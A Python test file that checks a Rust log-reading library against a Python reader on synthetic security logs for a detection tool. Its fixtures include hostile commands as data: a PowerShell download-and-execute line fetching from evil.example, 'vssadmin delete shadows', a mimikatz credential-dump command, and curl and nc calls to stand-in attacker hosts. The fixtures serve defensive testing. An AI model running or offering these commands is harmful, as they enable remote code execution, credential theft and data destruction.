"""One piece of a log, and a whole file, read by the Rust library and by Python: the same rows,
summary, columns and log lines, and the same raw_results.json.

    FUSION_RS_TEXTS=<folder of logs, .gz or not>   compares these too; FUSION_RS_BYTES: how much of each"""
import copy
import gzip
import io
import json
import os
import re
import sys
import tempfile
import unittest
import zipfile
from unittest import mock

for _p in (os.path.dirname(os.path.abspath(__file__)),
           os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import external_logs as X, native  # noqa: E402

TIME = re.compile(r" in \d+s")
WINDOW = {"start": "2026-12-06T02:00:00Z", "end": "2026-12-06T04:00:00Z"}


def lines(rows):
    return "\n".join(json.dumps(r) for r in rows)


SYSMON = [{"time": f"2026-12-06T0{i // 60}:{i % 60:02}:00Z", "host": "WS01", "user": f"u{i % 7}", "Channel": "Microsoft-Windows-Sysmon/Operational",
           "EventID": 1, "Image": "C:\\Windows\\System32\\vssadmin.exe" if i % 50 == 3 else "C:\\Windows\\System32\\whoami.exe",
           "CommandLine": "vssadmin delete shadows /all /quiet" if i % 50 == 3 else "whoami /all"} for i in range(400)]
LOGONS = [{"TimeGenerated": f"2026-12-06T03:{i // 60:02}:{i % 60:02}Z", "Computer": "DC01.corp.local", "Channel": "Security", "EventID": 4625,
           "TargetUserName": f"user{i}", "IpAddress": "198.51.100.7", "LogonType": 3, "Status": "0xC000006D"} for i in range(150)]
CLOUDTRAIL = [{"eventTime": f"2026-12-06T03:00:{i:02}Z", "eventSource": "iam.amazonaws.com", "eventName": "CreateAccessKey" if i % 9 == 0 else "ListUsers",
               "sourceIPAddress": "203.0.113.9", "awsRegion": "us-east-1", "userIdentity": {"type": "IAMUser", "userName": "bob", "arn": "arn:aws:iam::1:user/bob"},
               "requestParameters": {"userName": "alice"}} for i in range(40)]
TEXTS = {
    "sysmon": lines(SYSMON), "logons": lines(LOGONS), "cloudtrail": lines(CLOUDTRAIL),
    "records": json.dumps({"Records": CLOUDTRAIL}),
    "csv": "time,src_ip,dst_ip,action,severity,user\n" + "\n".join(
        f"2026-12-06 0{i % 9}:10:00,10.0.0.{i},192.0.2.8,{'deny' if i % 3 else 'allow'},{'high' if i % 40 == 0 else 'info'},bob{i}" for i in range(90)),
    "leftovers": lines(SYSMON[:60]) + "\nsomething else from 198.51.100.7 for evil.example\n   \nplain words\n",
    "syslog": "\n".join(f"Dec  6 03:{i % 60:02}:00 web01 sshd[{i}]: Failed password for root from 198.51.100.{i % 20} port 22 ssh2" for i in range(90)),
    "text": "We saw 198.51.100.7 on evil.example\nand mimikatz sekurlsa::logonpasswords on WS01\n" * 5,
    "nothing": "", "spaces": "  \n \n", "deep": "[" * 3000 + "]" * 3000,
    "odd": '{"time": "2026-12-06T03:00:00Z", "host": "A\\ud83d\\ude00", "n": 1e400, "x": NaN, "big": 123456789012345678901234567890, "l": [1, [2, {"a": null}]]}\n' * 3,
}
GIVEN = {
    "events": ("Windows event log", [{"EventID": 4624, "Computer": "WS01.corp.local", "TimeCreated": f"2026-12-06T03:00:{i:02}Z", "Channel": "Security",
                                      "TargetUserName": "ann", "TargetDomainName": "CORP", "SubjectUserName": "WS01$", "IpAddress": "10.0.0.4"} for i in range(30)]),
    "script": ("script", [{"text": "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')", "line": 1, "powershell_command": "x"}]),
    "mail": ("e-mail", [{"body": "pay to 198.51.100.7 now", "links": "http://evil.example/x", "received": "2026-12-06T03:00:00Z", "from": "a@evil.example"}]),
}


def endpoint_exports():
    """Each EDR's own form of an event, and a Windows event as each tool exports it"""
    from test_endpoint_edr_exports import ACTS, MAC
    from test_endpoint_windows_exports import EVENTS, EveryTool
    for row in [a[1] for a in ACTS] + MAC + FLOWS:
        yield str(row)[:90], lines([row] * 3)
    yield "every EDR in one file", lines([a[1] for a in ACTS] + MAC)
    for form in EveryTool.FORMS:
        yield form.__name__, form(EVENTS)


FLOWS = [
    {"node_name": "n1", "time": "2026-05-02T02:55:56Z", "node_labels": {"id": "0" * 32}, "process_exec": {
        "process": {"binary": "/usr/bin/curl", "arguments": "http://evil.example/a", "uid": 0, "cwd": "/tmp"}, "parent": {"binary": "/bin/sh", "arguments": "-c x"}}},
    {"node_name": "n1", "time": "2026-05-02T02:55:56Z", "process_connect": {"process": {"binary": "/usr/bin/nc", "uid": 1000}, "destination_ip": "198.51.100.7", "destination_port": 4444}},
    {"fv": "nvzFlow_v3", "fst": "1777690556", "da": "198.51.100.7", "dp": "443", "sa": "10.0.0.4", "pn": "powershell.exe", "pa": "alice", "liuida": "ws01", "pr": "6"},
    {"meta_hostname": "ws01", "path": "C:\\Windows\\System32\\cmd.exe", "cmdline": "cmd /c whoami", "username": "alice", "calendar_time": "2026-05-02 02:55:56"},
]


def halves(text):
    ls = text.splitlines(True)
    return [text] if len(ls) < 4 else ["".join(ls[:len(ls) // 2]), "".join(ls[len(ls) // 2:])]


def run(rust, parts, **o):
    known, out, said = {}, [], []
    with mock.patch.object(native, "on", lambda: rust):
        for p in parts:
            rows, s = X._read_piece("", "", copy.deepcopy(p), lambda m, level="info": said.append((TIME.sub("", m), level)), use_model=False, known=known, **o)
            assert rust == (not isinstance(rows, list)), "the other reader took it"
            out.append((rows.rows() if rust else rows, s))
    return out, {k: known.get(k) or {} for k in ("mapping", "scales")}, said


@unittest.skipIf(native.lib is None, "fusion_rs is not built")
class Piece(unittest.TestCase):
    maxDiff = 3000

    def same(self, parts, **o):
        b, kb, lb = run(True, parts, **o)
        try:
            a, ka, la = run(False, parts, **o)
        except RecursionError:                             # json of Python 3.11 on "deep"; the library reads it
            return
        for (ra, sa), (rb, sb) in zip(a, b):
            for i, (x, y) in enumerate(zip(ra, rb)):
                x, y = json.dumps(x, default=str), json.dumps(y, default=str)
                if x != y:
                    self.fail(f"row {i}\npython {x[:3000]}\nrust   {y[:3000]}")
            self.assertEqual(len(ra), len(rb))
            self.assertEqual(json.dumps(sa, default=str), json.dumps(sb, default=str))
        self.assertEqual(json.dumps(ka), json.dumps(kb))
        self.assertEqual(la, lb)

    def test_texts(self):
        for name, text in TEXTS.items():
            for o in ({}, {"window": WINDOW}, {"quiet": True}, {"where": {"host": "H1", "user": None}, "about": "logs/x.json "}):
                with self.subTest(name, **o):
                    self.same(halves(text), **o)

    def test_every_endpoint_export(self):
        for name, text in endpoint_exports():
            with self.subTest(name):
                self.same([text])

    def test_rows_of_the_file_readers(self):
        for name, rows in GIVEN.items():
            for o in ({}, {"window": WINDOW, "where": {"host": "H1", "user": "ann"}}):
                with self.subTest(name, **o):
                    self.same([rows, rows], **o)

    def test_a_whole_file(self):
        z = io.BytesIO()
        with zipfile.ZipFile(z, "w") as f:
            for n, t in (("a/sysmon.json", TEXTS["sysmon"]), ("a/fw.csv", TEXTS["csv"]), ("a/run.ps1", "whoami\nvssadmin delete shadows /all /quiet\n"),
                         ("b/note.txt", TEXTS["text"])):
                f.writestr(n, t)
        for name, data in (("x.zip", z.getvalue()), ("s.json", TEXTS["sysmon"].encode()), ("l.json", TEXTS["leftovers"].encode())):
            for most in (X.MAX_ROWS, 100):
                got = []
                for rust in (False, True):
                    with tempfile.TemporaryDirectory() as d, mock.patch.object(native, "on", lambda: rust), mock.patch.object(X, "MAX_ROWS", most), \
                            mock.patch.object(X, "PIECE_CHARS", 20_000), mock.patch.object(X, "_room", lambda *a: None), \
                            mock.patch("services.fusion.part_workers._take", lambda n: 0), \
                            mock.patch("services.fusion.llm_sim._use_real", lambda: False), \
                            mock.patch.object(X, "downloads_dir", lambda r: os.path.join(d, "run")):
                        with open(os.path.join(d, name), "wb") as f:
                            f.write(data)
                        said = []
                        s = X.ingest("", "r", os.path.join(d, name), "auto", lambda m, level="info": said.append((TIME.sub("", m), level)), name=name)
                        with open(os.path.join(d, "run", "raw_results.json")) as f:
                            got.append((f.read(), json.dumps(s, default=str), said))
                with self.subTest(name, most=most):
                    self.assertEqual(got[0][1:], got[1][1:])
                    self.assertEqual(json.loads(got[0][0]), json.loads(got[1][0]))
                    self.assertTrue(got[0][0] == got[1][0], "the files differ")

    def test_a_failure_goes_to_python(self):
        said = []
        with mock.patch.object(native, "on", lambda: True), mock.patch.object(native.lib, "read_piece", side_effect=ValueError("x")):
            rows, _ = X._read_piece("", "", TEXTS["sysmon"], lambda m, level="info": said.append(m), use_model=False)
        self.assertIsInstance(rows, list)
        self.assertIn("standard reader", said[0])

    def test_a_rule_that_only_python_can_read_is_not_lost(self):
        with tempfile.TemporaryDirectory() as d:
            mine = os.path.join(d, "local.yaml")
            with open(mine, "w") as f:
                f.write("native:\n- {id: mine, fields: [message], match: 'a(?-i:B)', severity: high}\n- {id: mine2, fields: [message], match: 'xyz(?<!q)', severity: high}\n")
            said = []
            with mock.patch.object(X, "LOCAL_RULES", (mine,)), mock.patch.object(native, "on", lambda: True):
                rows, _ = X._read_piece("", "", '{"time":"2026-12-06T03:00:00Z","host":"h","message":"aB"}\n' * 3, lambda m, level="info": said.append(m), use_model=False)
                rows = rows if isinstance(rows, list) else rows.rows()
            self.assertIn("mine", str(rows[0]["n"].get("detected_by")), said)

    def test_real_logs(self):
        folder, size = os.getenv("FUSION_RS_TEXTS"), int(os.getenv("FUSION_RS_BYTES") or 1_000_000)
        if not folder:
            self.skipTest("FUSION_RS_TEXTS is not set")
        for name in sorted(os.listdir(folder)):
            with (gzip.open if ".g" in name or ".ndj" in name or ".json" in name else open)(os.path.join(folder, name), "rb") as f:
                try:
                    data = f.read(size)
                except gzip.BadGzipFile:
                    with open(os.path.join(folder, name), "rb") as g:
                        data = g.read(size)
            with self.subTest(name):
                self.same(halves(data[:data.rfind(b"\n") + 1].decode("utf-8", "replace")))


if __name__ == "__main__":
    unittest.main()
